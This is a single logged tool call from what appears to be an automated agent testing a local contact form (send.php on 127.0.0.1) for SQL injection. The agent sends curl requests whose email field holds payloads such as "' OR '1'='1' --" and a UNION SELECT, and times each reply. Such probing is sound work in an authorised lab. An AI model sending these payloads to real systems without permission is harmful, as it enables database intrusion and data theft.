# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"post(){ curl -s -o /tmp/r.txt -w '%{time_total}' -X POST http://127.0.0.1:32867/send.php --data-urlencode \"email=$1\" --data-urlencode \"fullname=t\" --data-urlencode \"phone=123\" --data-urlencode \"subject=t\"; echo \" | $1\"; grep -c 'Contact sent successfully' /tmp/r.txt; }\npost good@example.com\npost \"a'@b.com\"\npost \"a\\\"@b.com\"\npost \"x' OR '1'='1' -- @b.com\"\npost \"1' UNION SELECT 1,2,3 -- @b.com\"\npost \"invalid'\""},"identifier":"curl_email_sqli_tests"}
```

